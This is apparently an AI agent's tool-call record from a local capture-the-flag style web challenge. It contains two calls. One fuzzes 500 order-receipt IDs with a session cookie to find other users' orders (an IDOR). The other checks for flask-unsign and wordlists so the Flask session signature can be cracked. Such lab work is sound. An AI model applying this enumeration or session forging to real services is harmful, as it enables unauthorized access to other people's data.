# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"expectations":"除 test 自身订单（300123/300214/300327/300481）外出现 200 即为越权","identifier":"fuzz_receipt_range_300000","params":{"concurrent":20,"exclude-code":"401","fuzztag":true,"headers":{"Cookie":"session=eyJ1c2VyX2lkIjoxMDAzMn0.aw10MQ.XR7UGs9W4JWu1WqjZIBhjnXDJzA"},"keyword":"flag","max-body-size":200,"max-requests":500,"method":"GET","timeout":10,"url":"http://127.0.0.1:32911/order/{{int(300000-300500)}}/receipt"},"reason":"枚举 300000-300500 订单 ID 的回执，筛选非 401 响应寻找可访问的他人订单","tool_name":"do_http_request"},{"expectations":"确认本机是否存在 flask-unsign 或 flask 库","identifier":"check_flask_unsign","params":{"command":"which flask-unsign; python3 -c \"import flask_unsign; print('flask_unsign ok')\" 2\u003e\u00261 | tail -1; ls /usr/share/wordlists 2\u003e/dev/null | head"},"reason":"检查是否具备破解 Flask session 签名的本地工具","tool_name":"bash"}],"identifier":"fuzz_receipt_ids_a"}
```

